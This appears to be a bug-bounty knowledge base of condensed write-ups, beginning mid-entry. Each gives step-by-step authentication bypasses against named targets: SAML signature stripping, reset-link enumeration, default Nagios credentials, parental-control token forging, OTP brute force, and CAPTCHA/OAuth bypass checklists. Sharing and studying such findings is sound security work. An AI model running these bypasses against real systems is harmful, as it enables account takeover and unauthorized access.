3. Inner navigation bounced back to `/auth/login`, so confirm in Burp and repeat on the real hostname (SecurityTrails showed the IP belonged to the company's admin subdomain).
4. `GET /;/admin` and `/;/role/show/1` returned the admin panel and its configuration pages - full administrative read access, including customer data.
5. The stack was a Grails app with an unpatched Spring Security Core plugin (CVE-2022-41923): the security filter chain matches the raw path while the servlet container strips matrix parameters, so `/;/admin` reaches the controller without passing the filter.
6. Impact evidence: customer data (credit and virtual cards, a 21-million-record database, 5 million transactions) plus server configuration pages.
7. Report the exact bypass path with the CVE reference; triage raised it from High to Critical 10.0 and paid the maximum bounty.
Root cause: The Grails Spring Security Core plugin matched its URL rules against the raw request path while the servlet container stripped `;` matrix parameters before routing, so `/;/admin` reached protected controllers without ever passing the authentication filter.

> Source: https://medium.com/@nanwinata/a-big-company-admin-panel-takeover-4500-9520a6c83430

---

## WordPress Bookit CVE-2023-2834: patch-diff on plugins.trac gave an auth bypass that logs in as any user by email

**Target:** WordPress Bookit plugin < 2.3.6

**Severity/Bounty:** CVE-2023-2834 - CVSS 9.8 unauthenticated auth bypass

1. Pick a plugin CVE from Wordfence/Patchstack and open `https://plugins.trac.wordpress.org/log/<plugin>/` to get at least two revisions: the vulnerable release and the first patched one.
2. Diff the two revisions in the Trac changeset view (From patched To vulnerable) and read the changed functions, not the whole plugin.
3. In Bookit, the diff lands in `get_customer()` in `/includes/classes/CustomerController.php`: it takes `user_id` from the request, falls back to the user-supplied `email` when `user_id` is absent, resolves it through `Customers::save_or_get_wp_user()`, then calls `wp_clear_auth_cookie()` + `wp_set_auth_cookie(<that user id>)` for unauthenticated bookings.
4. Stand up WordPress with the vulnerable plugin and the `[bookit]` shortcode, fill in a booking with the administrator's email address as the customer email, and submit.
5. The response sets an auth cookie for the resolved user - reload and you are the administrator, with no password and no code.
6. Report with the diff hunk and the request; upgrade to 2.3.6+ and re-test the same booking.
Root cause: The booking handler resolved a customer from a user-supplied email and then called wp_set_auth_cookie() for that user's ID, authenticating the requester as any account whose email they knew.

> Source: https://infosecwriteups.com/reversing-wordpress-cves-baby-steps-1069feb50dd4

---

## A monitoring dashboard on a government site was reachable with the factory Nagios credentials

**Target:** Indian PMO / CERT-IN web infrastructure (pmindia.gov.in and related hosts)

**Severity/Bounty:** High (unauthenticated monitoring access)

1. While walking the site's endpoints, find an exposed monitoring interface (Nagios) on one of the subdomains.
2. Try the factory credentials on the login form: `nagiosadmin` / `nagios`, `nagiosxi` / `admin`, and the vendor defaults - one combination works.
3. With that session, browse the dashboard: host and service status, checks and contact configuration are readable, and the host list exposes internal infrastructure and hostnames.
4. Report to the national CERT (incident@cert-in.org.in) with the Nagios login proof and the exposed host list; they confirmed and fixed it within a week.
5. Takeaway: monitoring interfaces (Nagios, Zabbix, Grafana, Kibana, cPanel) leak topology and often ship default credentials - always try defaults and unauthenticated API paths on them.
Root cause: A Nagios monitoring instance was exposed to the internet with its default administrator credentials, giving unauthenticated visibility of internal infrastructure.

> Source: https://biswajeetray7.medium.com/uncovering-vulnerabilities-security-flaws-discovered-on-the-indian-prime-ministers-website-7815014451d7

---

## The mobile site marked the phone number verified, so the desktop checkout skipped the verification entirely

**Target:** E-commerce platform (bug bounty)

**Severity/Bounty:** Medium (accepted and fixed by the client)

1. Register on the desktop site with a random, unverified mobile number; the app blocks ordering until the number is verified.
2. Log the same account in on the mobile site (`m.target.com`), which runs a different backend.
3. The mobile backend marks the number as verified although no OTP was ever requested, so the shared account state now claims "verified".
4. Return to the desktop site and place the order - the verification prompt no longer appears and the cash-on-delivery order completes.
5. Report the mismatch: verification state must only be set by the verification flow itself, never by whichever backend happens to handle the request.
6. Test every first-party variant (mobile, desktop, API, app) with the same account, and check whether the unverified number also weakens OTP-based login and reset flows.
Root cause: The mobile and desktop backends disagreed on the verification state and the mobile one set the phone number as verified without an OTP, so the desktop checkout trusted a flag that was never legitimately obtained.

> Source: https://jowin922.medium.com/bypass-mobile-phone-verification-using-mobile-website-e18c4db87292

---

## The admin panel authenticated in the browser, so the credentials were sitting in the public JavaScript

**Target:** Isolated web application (independent site)

**Severity/Bounty:** Critical (backend takeover)

1. A short directory brute force surfaces a `/Console` directory - the application's backend.
2. The login form rejects common credentials with an alert box "Please check your details" - no server request, no error page.
3. That alert means the authentication is decided in the frontend, so the credentials must be in the JavaScript.
4. Walk the site's JS and search for the error string; the matching file contains the username (`admin`) and the password.
5. Log in with them: the backend is open, no server-side check ever ran.
6. Report it as a credential exposure plus a missing server-side authentication check - the frontend "login" was the only thing standing between the internet and the admin panel.
Root cause: The admin console performed authentication entirely in client-side JavaScript with hardcoded credentials, so the backend had no server-side authentication check at all.

> Source: https://medium.com/@Unix_Sec/backend-takeover-due-to-js-based-authentication-2d0ec3ea6bf1

---

## SAML response tampering: swap the user id and delete the signature, and the service provider logged the tester in as another user

**Target:** SAML SSO application (bug bounty)

**Severity/Bounty:** Critical (account takeover without credentials)

1. Sign up and log in with SSO: the service provider posts a SAML Response to its assertion consumer service.
2. Log in again with a second account and capture that request - the response contains the user identifier (NameID / user id) you want to impersonate.
3. Decode the base64 SAML response, replace the identifier with the second account's id, and re-encode it.
4. The signature is the problem: many implementations only verify when a signature is present. Empty the `Signature` value, or delete the whole `Signature` element, so the assertion arrives without one.
5. Replay it to the ACS endpoint: the service provider accepts the unsigned, tampered assertion and creates the session for the other user.
6. Report with both the original and the tampered assertion, and stress the two root causes: the signature must be mandatory (and validated against the IdP certificate, including `SignedInfo`), and the assertion must not be trusted when unsigned.
Root cause: The service provider accepted a SAML assertion whose signature was missing and whose subject identifier the attacker had edited, so the attacker authenticated as another user.

> Source: https://medium.com/@Xt3sY/saml-authentication-bypass-leads-to-account-takeover-f9aaa37a34fe

---

## The password-reset link validated only the user id, so the id range could be walked and every password reset

**Target:** Web application (bug bounty)

**Severity/Bounty:** Critical (account takeover)

1. Capture the reset link from the mailbox: `https://example.com/Account/ResetPassword?uid=MTAwNzI5&v=6wR3uhoKkkkvyPczPSdvN%2bdSPrvGnhuibE%3d&ts=637581561547&dd=XcviVw9v2oMde/Q4VnMI`.
2. Use the link, then use it again: it still works - the reset token is not single-use.
3. Remove `ts` and `v` from the URL: the flow is unaffected, so the server validates nothing but the `uid`.
4. `uid` is base64 of a small sequential number (`MTAwNzI5` -> `100729`) and it never changes for an account - so the "secret" part of the link is not secret.
5. Walk the range with Burp Intruder (100000-200000 in the write-up), submitting the new password each time: the accounts in the range get their password reset.
6. Report with the link anatomy and the range result; the reset link must carry a single-use, short-lived, server-verified token bound to that account, and the uid alone must never be sufficient.
Root cause: The reset endpoint accepted a user identifier without a valid single-use token, and the identifier was a guessable sequential number, so any account in the range could have its password changed.

> Source: https://medium.com/@Mr3Moe/a-misconfiguration-in-the-password-reset-process-can-lead-to-an-account-takeover-30c43e17d744

---

## Apple parental-control bypass by forging the dsid+timestamp authorization token

**Target:** Apple (appleid.apple.com / familyws.icloud.apple.com)

**Severity/Bounty:** duplicate, $0 (later fixed)

1. Parental-control settings changes authorize with a base64 token made of only two values: dsid (a unique integer per Apple ID) and a timestamp.
2. Get the child account's dsid: take the 'caw' cookie from the logged-in (restricted) account's browser storage and request https://familyws.icloud.apple.com:443/api/family-members - the response's currentDsid is the account dsid.
3. Brute-force the timestamp component (epoch milliseconds; ignore the last 3-4 digits and work in minutes): tokens are valid within ~3-4 minutes of the parent's last action, and the endpoint has no rate limit.
4. Forge the custom token and send it with a settings-change request - age restrictions can be disabled, the parental PIN changed/removed and the recovery email altered, propagating across all Apple services (TV, Music, Podcasts).

Root cause: The parental-control authorization token is composed solely of guessable values (account dsid + wall-clock timestamp) with no rate limit and no binding - brute-forceable by the restricted child account itself.

> Source: https://medium.com/@sam0-0/bypassing-parental-control-on-whole-apple-eco-system-1c6975c24105

---

## OTP brute force + public GitLab recon chain to full admin panel

**Target:** private program (site.com)

**Severity/Bounty:** ->

1. Login/registration uses phone or email + an OTP code; no restriction on OTP attempts, so the code can be brute-forced for any account.
2. subfinder found gitlab.site.com, admin.site.com and admin2.site.com.
3. gitlab.site.com's repository was public - the list of admins and their emails was readable.
4. admin.site.com is a normal login page; admin2.site.com shows a welcome page (no login prompt) when visited with a normal user's session cookie - authorization is decided from cookies.
5. Enter the admin's email (from GitLab) in the login, brute-force the OTP, log in as admin - admin2.site.com then renders the complete control panel.

Root cause: Unlimited OTP verification attempts, a public GitLab repo leaking admin identities, and an admin panel gated only by the session cookie's role with no server-side re-check.

> Source: https://medium.com/@rogxoorsafe/bug-bounty-how-i-found-my-first-vulnerability-and-how-could-i-access-the-admin-panel-using-it-899d75da2f37

---

## Email verification bypass by flipping the status field in a GraphQL resend-verification mutation ($1200)

**Target:** private Bugcrowd program

**Severity/Bounty:** P2, $1200

1. The app prompts to verify the email before unlocking a feature; intercept the "send" request - it is a GraphQL mutation: [{"operationName":"solutionsResendEmailVerification","variables":{"input":{"entityId":"511","status":"PENDING","requestReferrer":"SOLUTIONS_CREATE"}},"query":"mutation solutionsResendEmailVerification($input: ResendEmailInput!) { resendEmailVerification(input: $input) { success __typename } }"}]
2. Change the status value from "PENDING" to "VERIFIED" and send the mutation.
3. Refresh the page - the feature is unlocked without ever touching the emailed verification link.
4. Initially triaged P4; the program later found the mutation does not just update the UI flag but actually sets the email to verified in the backend (fraud/spoofed-account potential) and raised it to P2.

Root cause: The resend-verification mutation accepts the verification status from client input and applies it to the account's backend verification state.

> Source: https://medium.com/@akrachliy/email-verification-bypass-from-p4-to-p2-50fa3dde8e5f

---

## Auth0 signup bypass - replaying the login request against /dbconnections/signup creates unauthorized accounts ($1,600)

**Target:** Bugcrowd program using Auth0

**Severity/Bounty:** $1,600

1. Visit the login page, enter a dummy email/password and intercept the login request in Burp.
2. Extract the Auth0 parameters from the request: client_id, connection (and other values).
3. Send the request to Repeater and change the path from /usernamepassword/login to /dbconnections/signup.
4. Rename the username parameter to email in the body (the signup endpoint accepts email only).
5. Send - the account is created despite registration being intended as closed/controlled; log in with the new credentials for unauthorized application access.

Root cause: The Auth0 tenant exposes the database-connections signup endpoint for an application whose registration is supposed to be restricted, so the public login flow can be repointed to /dbconnections/signup to mint accounts.

> Source: https://naumankh4n.medium.com/a-click-can-cause-1600-auth0-misconfig-9234aedad55c

---

## A strange tale of email verification bypass - the OTP validates address Y but verifies address X

**Target:** redacted.com and xyz.com (undisclosed)

**Severity/Bounty:** -> (two verified bypasses)

1. Variant 1 (change-email OTP): start changing your email to X (an address you do NOT control); intercept the request in Burp and change the email parameter to Y (one you DO control); forward it.
2. The OTP arrives at Y. Enter it - and the server verifies the ORIGINAL address X: you now own a verified account under an email you never had access to.
3. Variant 2 (registration re-entry): register with noaccess@gmail.com; on the verification page use the 'Didn't Receive the Email / Wasn't the Email Correct' option and re-enter haveaccess@gmail.com - the validation link arrives there.
4. Go BACK one step and use the re-enter option again, this time re-entering noaccess@gmail.com (the first address).
5. Open the validation link that was sent to haveaccess@gmail.com - the account under noaccess@gmail.com is now verified/activated.
6. Technique: email-verification flows often bind the OTP to the request/session but verify the FIRST-submitted address - always split 'where the code is sent' from 'which address gets verified' by intercepting the resend/change step.

Root cause: The verification backend sends the OTP to the currently-submitted address but marks the originally-registered address as verified, decoupling code delivery from the verified identity.

> Source: https://medium.com/@Arioex/a-strange-tale-of-email-verification-bypass-5eda231d14d8

---

## Stale registration link re-activates a changed email - NASA Earthdata verification bypass

**Target:** NASA Earthdata Login (urs.earthdata.nasa.gov)

**Severity/Bounty:** -> (verified bypass; triaged N/A - no user impact)

1. Register an attacker account with attacker@gmail.com and complete the initial email verification - KEEP the original activation link.
2. In Edit Profile, change the email to earth.admin@nasa.gov (an address you do not control): you are logged out with 'profile is PENDING until you verify your email'; the verification email goes to the nasa.gov mailbox you cannot read.
3. Attempts to log in with either email bounce back to the verification page.
4. BYPASS: open the ORIGINAL registration verification link (from step 1) that was sent to attacker@gmail.com - 'Your profile has been activated. Log into Earthdata Login system'.
5. Log in as earth.admin@nasa.gov with the attacker password - access granted; the profile shows Email: Verified for the nasa.gov address.
6. NASA marked it N/A (no pre-existing victim mailbox owner = no user impact), but the verification bypass itself is real and reproduced.
7. Technique: registration/activation links are often single-purpose but NOT invalidated by a later email change - always replay OLD verification links after changing the account's email address.

Root cause: The original registration activation link remains valid after an email change and verifies whatever address is currently on the account, decoupling email ownership from verification.

> Source: https://medium.com/@Ajakcybersecurity/an-email-authentication-bypass-but-marked-as-n-a-in-nasa-domain-a47977aed8bd

---

## Unauthenticated LocalStorage - the app pre-populates OTHER users' account data before login

**Target:** social live-streaming app, Bugcrowd (phone-number login, 4-digit SMS code)

**Severity/Bounty:** -> (auth bypass)

1. Map the login flow: signup/login with phone number, a 4-digit verification code is sent by SMS.
2. Create an account with an arbitrary phone number, enter a random 4-digit code, and intercept the verification request in Burp.
3. Inspect the RESPONSE to the code-verification request: it contains fields (username, accountID, hostname, port) that look like what the server needs to validate the code.
4. Hunt for those values as an unauthenticated visitor: open the application URL in a private window (NOT logged in) and inspect Local Storage.
5. Local Storage is already populated with username, accountID, hostname and port of OTHER users - the values rotate randomly per visit (leaked cross-user data).
6. Replay the verification request using another user's leaked values - the code check is bypassed and you are logged in as that user.
7. Technique: never skip the Local Storage / sessionStorage tab on the UNAUTHENTICATED version of an SPA - pre-login population with rotating user data means the backend seeds client storage from a shared pool, and whatever the verification flow needs is already sitting there.

Root cause: The application seeds Local Storage with other users' account identifiers before authentication, and the verification-code check trusts client-supplied account fields that the leak exposes.

> Source: https://medium.com/@kritikasingh06/authentication-bypass-due-to-sensitive-data-exposure-in-local-storage-8a706c798800

---

## Employee-only portal - swap the email domain in EVERY request of the flow

**Target:** *.example.com wildcard program (redacted; public program)

**Severity/Bounty:** P1 (duplicate)

1. On a wildcard-scope target, find a bare subdomain that renders nothing useful (subdomain.example.com).
2. Fuzz for hidden functionality: ffuf -u https://subdomain.example.com/FUZZ -w wordlist.txt uncovers /register and /login endpoints.
3. Both pages declare employees-only (email domain must be example.com).
4. Intercept the REGISTER request and change every example.com occurrence in the email to your own domain (gmail.com) - the API CREATES the account (response confirms) even though the UI claimed employees-only.
5. Move to login: it is also employees-only - intercept the login request and edit the email to your gmail address.
6. Click Get OTP: the OTP is sent to YOUR email despite the employee-only rule.
7. Enter the OTP, intercept the OTP-verify request, and edit the email to your gmail address AGAIN - logged in. Full unauthorized access to the employees-only application.
8. Reported; P1 (unfortunately a duplicate).
9. Technique: (1) 'employees-only' / domain-restricted portals usually enforce the domain rule in exactly ONE place (UI, one endpoint, or one step of the flow) - the counter-move is to tamper the email domain in EVERY request the flow makes (register, OTP request, OTP verify), not just the first; (2) bare subdomains with no UI still hide register/login endpoints - a single wordlist fuzz pass on them is cheap; (3) server-response confirmation ('email is created') beats the UI's error message - trust the API response, keep the flow moving through every subsequent intercepted request.

Root cause: The employees-only email-domain restriction was enforced only in the UI and at scattered points of the authentication flow, while the register, OTP-request, and OTP-verify APIs each accepted arbitrary email domains, allowing complete unauthorized registration and login.

> Source: https://medium.com/@mohamed.yasser442200/duplicate-p1-in-public-program-aa9ade8f61c3

---

## A registration endpoint with upsert semantics - existing email + new password silently overwrites the account

**Target:** BB (parent-communication/school-safety platform) Parents mobile app backend; HackerOne; $4,000, fixed

**Severity/Bounty:** any parent's account hijacked with only their email address (password overwritten; profile data untouched); critical given the platform's student-safety role

1. Extract the app's endpoint surface first: pull the JavaScript bundles the mobile/web app serves, harvest API paths, and build a custom wordlist; FFUF the path prefixes you observe (here the mobile app hit <host>/parents/application/v4/admin/, and fuzzing that prefix surfaced doRegistrationEntries - an unpublished registration handler the web UI never shows).
2. Map the handler's contract: GET returns 'Only POST request is allowed'; switch to POST with Content-Type: application/json and the error response names the two required parameters.
3. Test the exists-check with your OWN second account: POST {"email":"<your_other_account>","password":"New@12345"} - a registration endpoint is supposed to reject an already-registered email; here the response was success:1.
4. Verify the overwrite semantics: log in with the second account's ORIGINAL password (fails), then with the new password (succeeds) - profile and data untouched, only the password changed. The registration handler upserts the password field for existing accounts instead of erroring on duplicate email.
5. Confirm the ATO shape: repeat with a victim's email (no verification email is sent, no OTP, no old-password check) - the account is now accessible with the attacker-chosen password.
6. Technique: (1) registration endpoints are password-reset candidates - the 'email already registered' branch is the only thing separating signup from takeover, and alternate/hidden registration handlers (mobile-app API paths, /admin/ prefixed variants, versioned paths like /v4/) often skip the check the primary flow enforces; (2) fuzz observed path PREFIXES with JS-derived wordlists, not just directory roots - the unpublished sibling of a known endpoint is where the unguarded variant lives; (3) method+content-type negotiation (GET->POST, JSON body) reveals the parameter contract from error messages; (4) the tell that this is an overwrite and not an account-merge: the victim's profile data stays intact while the password swaps - report impact as 'password reset for arbitrary users', the direct-ATO framing.

Root cause: The registration handler treated the email+password pair as an upsert on the users table - it never branched on whether the email already existed and sent no verification to the registered address - so supplying an existing account's email with a new password performed an unauthenticated password reset.

> Source: https://medium.com/@s41n1k/how-i-found-a-critical-password-reset-bug-in-the-bb-program-and-got-4-000-a22fffe285e1

---

## CAPTCHA Bypass Techniques — Techniques

**Target:** N/A (reference: personal security KB)

1. Response manipulation — change fail to success
2. Use previously used (expired) captcha value
3. Use any token with same length (±1)
4. Remove captcha parameter entirely
5. Remove captcha parameter value only
6. Change method: POST → GET, remove captcha
7. Change body: form → JSON
8. OCR-based CAPTCHA solving
9. Check if CAPTCHA answer is in page source code
10. Reuse same captcha value with different session IDs
11. Add IP spoof headers: X-Forwarded-For: 127.0.0.1
12. Use nopecha.com for automated bypass

Root cause: N/A (reference technique, no target context)

---

## OAuth Implicit Flow — Authentication Bypass via Email Injection

**Target:** N/A (reference: personal security KB)

1. Start OAuth login flow, intercept all requests with Playwright or Burp
2. Note the response_type: token = implicit flow (vulnerable class), code = authorization code flow
3. Complete login as yourself — capture the POST to /authenticate (or equivalent endpoint)
4. Inspect POST body — look for email/username fields alongside the token
5. Replay the POST with victim's email but your valid token
6. If server logs you in as victim → server is trusting client-supplied identity instead of validating token
7. Also test: modify username, sub, or any identity field in the POST body

Root cause: N/A (reference technique, no target context)
